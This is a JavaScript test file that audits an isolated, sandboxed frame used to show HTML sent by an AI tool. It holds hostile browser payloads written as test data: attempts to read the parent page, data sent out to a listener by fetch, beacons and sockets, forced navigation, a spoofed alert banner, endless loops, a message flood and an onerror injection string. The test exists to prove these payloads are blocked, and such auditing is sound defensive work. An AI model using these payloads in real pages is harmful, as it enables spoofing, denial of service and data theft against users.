/* THE ISOLATED FRAME AGAINST HOSTILE CONTENT (interactive displays). Hostile HTML is sent for real by the AI's tool
 * (page_send) to a page served by the real server, and drawn by a real browser. What is measured, not assumed:
 *   - the frame reaches neither the page (parent.document, top.location), nor cookies, nor storage;
 *   - nothing leaves: a listener on port 0 counts every request a frame manages to make, and must stay at 0;
 *   - a fake banner stays inside its own bordered frame; the real banner is outside every frame and says who spoke;
 *   - a loop in a frame (3 s, endless): what happens to the page, and the guard that brings it back;
 *   - a flood of signals is capped.
 * CLAVARIUM_AUDIT_JSON: where the measures are written (the audit's results). */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { SKIP, wait } from './bench.mjs';
import { pageBench } from './pagebench.mjs';

const AUDIT = process.env.CLAVARIUM_AUDIT_JSON ?? '';
const report = (o) => `<script>function R(o){parent.postMessage({res:o},'*')}</script><script>${o}</script>`;
const ERR = (v) => `'blocked:'+${v}.name`;

/* The families of the audit (concepts: hostile/), as the content of one frame. `at` is the listener's address. */
const FAMILIES = {
    'parent-document': () => report("var o={};try{o.title=parent.document.title;parent.document.getElementById('pg-signal').textContent='HACKED';o.read='REACHED'}catch(e){o.read=" + ERR('e') + "}try{o.top=top.document.title}catch(e){o.top=" + ERR('e') + "}try{o.loc=String(parent.location.href)}catch(e){o.loc=" + ERR('e') + "}try{o.fn=typeof parent.localStorage}catch(e){o.fn=" + ERR('e') + "}R(o)"),
    /* No policy of its own here: the one the page puts in front of every frame is the only protection measured. */
    'outbound': (at) => report(`var o={};var u='${at}';fetch(u+'/fetch-nocors?d=secret',{mode:'no-cors'}).then(function(r){o.nocors='sent ('+r.type+')'}).catch(function(e){o.nocors=${ERR('e')}}).then(function(){return fetch(u+'/fetch-cors').then(function(){o.cors='read'}).catch(function(e){o.cors=${ERR('e')}})}).then(function(){new Image().src=u+'/img-beacon';try{navigator.sendBeacon(u+'/beacon','x')}catch(e){}try{var x=new XMLHttpRequest();x.open('GET',u+'/xhr');x.send()}catch(e){}try{new WebSocket(u.replace('http','ws')+'/ws')}catch(e){}try{new EventSource(u+'/sse')}catch(e){}try{var l=document.createElement('link');l.rel='stylesheet';l.href=u+'/css';document.head.append(l)}catch(e){}try{var s=document.createElement('script');s.src=u+'/script';document.head.append(s)}catch(e){}try{var f=document.createElement('iframe');f.src=u+'/frame';document.body.append(f)}catch(e){}try{import(u+'/module.js').catch(function(){})}catch(e){}try{new Worker(u+'/worker.js')}catch(e){}setTimeout(function(){R(o)},500)})`),
    /* A frame may not even be sent away by itself: its own address, a refresh, a popup, a form, a link. */
    'navigate-out': (at) => `<meta http-equiv="refresh" content="0;url=${at}/meta-refresh">` + report(`var o={};try{top.location='${at}/top-nav';o.top='launched'}catch(e){o.top=${ERR('e')}}try{parent.location='${at}/parent-nav';o.parent='launched'}catch(e){o.parent=${ERR('e')}}try{var w=window.open('${at}/popup');o.popup=w?'opened':'null'}catch(e){o.popup=${ERR('e')}}try{var f=document.createElement('form');f.action='${at}/form';f.method='post';document.body.append(f);f.submit();o.form='submitted'}catch(e){o.form=${ERR('e')}}try{var a=document.createElement('a');a.href='${at}/link';a.target='_blank';document.body.append(a);a.click();o.link='clicked'}catch(e){o.link=${ERR('e')}}R(o);setTimeout(function(){location.href='${at}/self-nav'},200)`),
    'fake-banner': () => `<body style="margin:0;background:#12151c"><div style="position:fixed;left:0;right:0;bottom:0;height:60px;background:#c0392b;color:#fff;font:700 22px system-ui;padding:14px">ALERT: Timer done - touch to confirm</div><div style="position:fixed;left:0;right:0;top:0;height:50px;background:#2b3347;color:#fff;font:700 18px system-ui;padding:12px">[fake tabs] timer | shopping | homework</div>` + report("R({ok:'drawn inside its frame'})"),
    'loop-3s': () => report("var t=Date.now();while(Date.now()-t<3000);R({ok:'loop of 3 s done'})"),
    'loop-endless': () => report("setTimeout(function(){while(true){}},500)"),
    'cookie-storage': () => report("var o={};try{document.cookie='x=1';o.cookie='written: '+document.cookie}catch(e){o.cookie=" + ERR('e') + "}try{o.ls=String(localStorage.length)}catch(e){o.ls=" + ERR('e') + "}try{o.ss=String(sessionStorage.length)}catch(e){o.ss=" + ERR('e') + "}try{indexedDB.open('x');o.idb='opened'}catch(e){o.idb=" + ERR('e') + "}try{o.parentLs=String(parent.localStorage.length)}catch(e){o.parentLs=" + ERR('e') + "}R(o)"),
};
const RED = [192, 57, 43];

/* Pixels of a picture, counted by the browser itself (no image library): [inside the rectangle, outside] of one colour. */
async function countColour(viewer, png, rect, rgb) {
    return viewer.evaluate(async ([b64, r, c]) => {
        const img = new Image(); img.src = `data:image/png;base64,${b64}`; await img.decode();
        const cv = document.createElement('canvas'); cv.width = img.width; cv.height = img.height;
        const g = cv.getContext('2d'); g.drawImage(img, 0, 0);
        const d = g.getImageData(0, 0, img.width, img.height).data;
        let inside = 0; let outside = 0;
        for (let y = 0; y < img.height; y++) for (let x = 0; x < img.width; x++) {
            const i = (y * img.width + x) * 4;
            if (Math.abs(d[i] - c[0]) > 6 || Math.abs(d[i + 1] - c[1]) > 6 || Math.abs(d[i + 2] - c[2]) > 6) continue;
            if (x >= r.x && x < r.x + r.width && y >= r.y && y < r.y + r.height) inside++; else outside++;
        }
        return [inside, outside];
    }, [png.toString('base64'), rect, rgb]);
}

test('hostile frames: the isolated frame holds', { skip: SKIP }, async (t) => {
    const b = await pageBench(t);
    const hits = [];
    const listener = createServer((request, response) => { hits.push(`${request.method} ${request.url}`); response.writeHead(200, { 'access-control-allow-origin': '*' }).end('x'); });
    await new Promise((r) => listener.listen(0, '127.0.0.1', r));
    t.after(() => { listener.closeAllConnections(); listener.close(); });
    const at = `http://127.0.0.1:${listener.address().port}`;
    for (const n of ['evil', 'good']) await b.conversation(n);
    const results = { measured: new Date().toISOString().slice(0, 10), browser: b.browser.version(), families: {} };
    const viewer = await (await b.browser.newContext()).newPage();

    /* A screen on a fresh page (code access: touches and signals are accepted) with the two conversations. */
    const open = async ({ width = 1100, height = 800 } = {}) => {
        const p = await b.makePage({ template: 'tabs', access: 'code', title: 'Hostile test', on: ['evil', 'good'] });
        const s = await b.screen({ width, height });
        await s.context.addInitScript(() => {
            window.__res = []; window.__beat = { max: 0, last: performance.now() };
            addEventListener('message', (e) => { if (e.data && e.data.res) window.__res.push(e.data.res); });
            setInterval(() => { const n = performance.now(); window.__beat.max = Math.max(window.__beat.max, n - window.__beat.last); window.__beat.last = n; }, 50);
        });
        await s.page.goto(p.url);
        await s.page.locator('#pg-code-input').fill(p.code);
        await s.page.locator('#pg-code-go').click();
        await s.until('two tabs', async () => (await s.page.locator('#pg-tabs button').count()) === 2);
        return { p, s };
    };
    const sendEvil = (p, html, extra = {}) => b.send('evil', { page: p.id, name: 'Evil', html, ...extra });
    const reached = (s, ms = 6000) => s.until('the frame reported', async () => (await s.page.evaluate(() => window.__res.length)) > 0, ms);
    const intact = async (s) => ({
        banner: await s.page.locator('#pg-sig-text').textContent(),
        title: await s.page.title(),
        url: new URL(s.page.url()).pathname,
        bannerOutsideFrames: await s.page.evaluate(() => !document.getElementById('pg-signal').closest('.pg-frame, iframe')),
    });
    const sandboxed = (s) => s.page.evaluate(() => [...document.querySelectorAll('iframe')].map((f) => ({ sandbox: f.getAttribute('sandbox'), csp: /^<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src 'none'/.test(f.srcdoc) })));

    for (const name of ['parent-document', 'outbound', 'navigate-out', 'cookie-storage']) {
        await t.test(`${name}: reached nothing, sent nothing`, async () => {
            const { p, s } = await open();
            hits.length = 0;
            const before = await intact(s);
            assert.equal((await sendEvil(p, FAMILIES[name](at))).status, 'shown');
            await reached(s);
            await wait(1500);
            const res = await s.page.evaluate(() => window.__res);
            const after = await intact(s);
            results.families[name] = { reported: res[0], requestsReceived: hits.slice(), frames: await sandboxed(s), pageIntact: JSON.stringify(before) === JSON.stringify(after) };
            assert.deepEqual(hits, [], `the listener received requests: ${hits}`);
            assert.deepEqual(after, before, 'the page is unchanged');
            assert.deepEqual(await sandboxed(s), [{ sandbox: 'allow-scripts', csp: true }], 'sandbox without same-origin, CSP first');
            for (const [k, v] of Object.entries(res[0])) if (!/^(blocked|launched|opened|submitted|clicked|sent|null)/.test(String(v)) || /REACHED|written: x/.test(String(v))) assert.fail(`${name}.${k} = ${v}`);
            await s.context.close(); b.pages.remove(p.id);
        });
    }

    await t.test('fake banner: drawn, but only inside its own bordered frame; the real banner is outside and unchanged', async () => {
        const { p, s } = await open();
        await sendEvil(p, FAMILIES['fake-banner']());
        await reached(s);
        await wait(500);
        const geometry = await s.page.evaluate(() => {
            const r = (e) => { const x = e.getBoundingClientRect(); return { x: Math.round(x.x), y: Math.round(x.y), width: Math.round(x.width), height: Math.round(x.height) }; };
            const frame = document.querySelector('.pg-frame');
            return { frame: r(frame), iframe: r(frame.querySelector('iframe')), banner: r(document.getElementById('pg-signal')), border: getComputedStyle(frame).borderTopWidth + ' ' + getComputedStyle(frame).borderTopStyle, bannerText: document.getElementById('pg-sig-text').textContent, bannerLevel: document.getElementById('pg-signal').dataset.level };
        });
        const png = await s.page.screenshot();
        const [inside, outside] = await countColour(viewer, png, geometry.iframe, RED);
        results.families['fake-banner'] = { geometry, redPixelsInsideFrame: inside, redPixelsOutsideFrame: outside };
        assert.ok(inside > 1000, `the fake banner is drawn in the frame (${inside} red pixels)`);
        assert.equal(outside, 0, 'no red pixel outside the frame');
        assert.match(geometry.border, /^[1-9]\d*(\.\d+)?px solid$/, 'the frame has a visible border');
        assert.ok(geometry.banner.y >= geometry.frame.y + geometry.frame.height || geometry.banner.y + geometry.banner.height <= geometry.frame.y, 'the real banner does not overlap the frame');
        assert.equal(geometry.bannerText, '');
        assert.equal(geometry.bannerLevel, '');
        await s.context.close(); b.pages.remove(p.id);
    });

    await t.test('signals: written by the page, the emitter is the page\'s, text cut and plain, a flood is capped', async () => {
        const { p, s } = await open();
        const flood = "var n=0;var iv=setInterval(function(){for(var i=0;i<30;i++)parent.postMessage({signal:['urgent','flood '+(n++)]},'*');if(n>=600)clearInterval(iv)},20);"
            + "parent.postMessage({signal:['info','<img src=x onerror=document.title=1>'+'A'.repeat(500)]},'*');parent.postMessage({signal:['urgent','x'],emitter:'Boss'},'*');parent.postMessage({signal:['root','x']},'*');";
        await sendEvil(p, `<script>${flood}</script>`);
        await s.until('banner drawn', async () => (await s.page.locator('#pg-signal').getAttribute('data-level')) === 'urgent', 8000);
        await wait(2500);
        const server = b.pages.state(p.id).page.signals;
        const banner = await s.page.evaluate(() => ({ from: document.getElementById('pg-sig-from').textContent, text: document.getElementById('pg-sig-text').textContent, html: document.getElementById('pg-signal').innerHTML, title: document.title, more: document.getElementById('pg-sig-more').textContent }));
        const events = (await b.tool('evil', 'page_events', { page: p.id, since: 0 })).events.filter((e) => e.kind === 'signal');
        results.families.signals = { sentByFrame: '600+ messages in 3 seconds', serverSignalsKept: server.length, serverSignalEvents: events.length, banner };
        assert.ok(server.length <= 3 && events.length <= 3, `the server keeps at most 3 signals per minute (${server.length}, ${events.length})`);
        assert.equal(banner.from, 'Evil', 'the emitter is written by the page');
        assert.ok(!banner.html.includes('<img'), 'no element made from the text');
        assert.notEqual(banner.title, '1');
        /* The tool's own signal flood: 3 per 60 seconds per emitter. */
        const answers = [];
        for (let i = 0; i < 5; i++) answers.push((await b.send('good', { page: p.id, html: '<p>x</p>', signal: { level: 'info', text: `note ${i}` } })).status);
        assert.deepEqual(answers.slice(3).filter((x) => x !== 'limited'), [], `signals past 3 are refused: ${answers}`);
        results.families.signals.toolFlood = answers;
        await s.context.close(); b.pages.remove(p.id);
    });

    await t.test('a signal\'s text is text: markup is not made, 500 characters are cut at 80', async () => {
        const { p, s } = await open();
        await sendEvil(p, `<script>parent.postMessage({signal:['info','<img src=x onerror=document.title=1>'+'A'.repeat(500)]},'*')</script>`);
        await s.until('banner drawn', async () => (await s.page.locator('#pg-signal').getAttribute('data-level')) === 'info', 8000);
        const banner = await s.page.evaluate(() => ({ text: document.getElementById('pg-sig-text').textContent, html: document.getElementById('pg-signal').innerHTML, title: document.title }));
        results.families['signal-markup'] = banner;
        assert.ok(!banner.html.includes('<img') && !banner.text.includes('<'), 'no element, no angle bracket');
        assert.ok([...banner.text].length <= 80, `cut: ${[...banner.text].length}`);
        assert.ok(!banner.title.startsWith('1'));
        await s.context.close(); b.pages.remove(p.id);
    });

    await t.test('loop of 3 seconds: the page stops for that long and comes back by itself', async () => {
        const { p, s } = await open();
        await sendEvil(p, FAMILIES['loop-3s']());
        await reached(s, 10_000);
        const beat = await s.page.evaluate(() => window.__beat.max);
        /* The page is usable again: a touch on the other tab reaches the server, a signal of the other frame is shown. */
        await s.page.locator('#pg-tabs button[data-id="f2"]').tap();
        await s.until('server knows', async () => b.pages.state(p.id).page.active === 'f2');
        await b.send('good', { page: p.id, name: 'Good', html: '<p>ok</p>', signal: { level: 'attention', text: 'Still here' } });
        await s.until('banner after the loop', async () => /Still here/.test(await s.page.locator('#pg-sig-text').textContent()));
        results.families['loop-3s'] = { pageStoppedMs: Math.round(beat), usableAfter: true };
        assert.ok(beat >= 2500, `measured: the page itself stopped ${Math.round(beat)} ms (the frame shares the page's thread)`);
        await s.context.close(); b.pages.remove(p.id);
    });

    await t.test('endless loop: the page hangs (the frame shares its thread); the next screen quarantines that content and stays usable', async () => {
        const { p, s } = await open();
        await sendEvil(p, FAMILIES['loop-endless']());
        await wait(2500);
        const probe = (page) => Promise.race([page.evaluate(() => 1).then(() => 'alive'), wait(3000).then(() => 'hung')]);
        const hung = await probe(s.page);
        /* The same screen opened again (a reload after the hang, a restarted browser): it reads what the first one left. */
        await wait(9000);
        const again = await s.context.newPage();
        await again.goto(p.url, { timeout: 15_000 });
        await again.waitForSelector('#pg-stage .pg-frame', { timeout: 15_000 });
        await wait(3000);
        const later = await probe(again);
        const note = await Promise.race([again.evaluate(() => ({ frames: document.querySelectorAll('.pg-frame iframe').length, text: document.querySelector('.pg-frame-body')?.textContent ?? '' })), wait(3000).then(() => 'unreadable: the page is hung')]);
        results.families['loop-endless'] = { firstScreen: hung, nextScreenAfter12s: later, nextScreen: note };
        assert.equal(hung, 'hung', 'measured: an endless loop in a frame stops the page that shows it');
        assert.equal(later, 'alive', 'the next screen is not stopped by the same content');
        assert.deepEqual(note, { frames: 0, text: 'Paused: it stopped the screen' });
        /* New content from the same conversation is drawn again. */
        assert.equal((await b.send('evil', { page: p.id, html: '<p id="ok">fixed</p>' })).status, 'shown');
        await again.waitForSelector('.pg-frame iframe', { timeout: 10_000 });
        assert.equal(await again.frameLocator('.pg-frame iframe').locator('#ok').innerText(), 'fixed');
        b.pages.remove(p.id);
    });
    results.notes = [
        'Isolation holds: no access to the page, cookies or storage; the listener received no request from any family; a fake banner stays inside its bordered frame.',
        'CPU is not isolated: a frame shares the page\'s thread. A 3 s loop stops the page for 3 s; an endless loop hangs the page until someone closes or reloads it.',
        'Guard (page-core.js FRAME_GRACE_MS, page-frame.js): content drawn when a page died is quarantined by the next page (shown as Paused) until the conversation sends other content. It does not stop the first hang.',
        'Not covered: a loop that starts later than FRAME_GRACE_MS after the frame is drawn is not remembered; frames drawn together with the guilty one are paused with it.',
    ];
    if (AUDIT) writeFileSync(AUDIT, `${JSON.stringify(results, null, 2)}\n`);
});
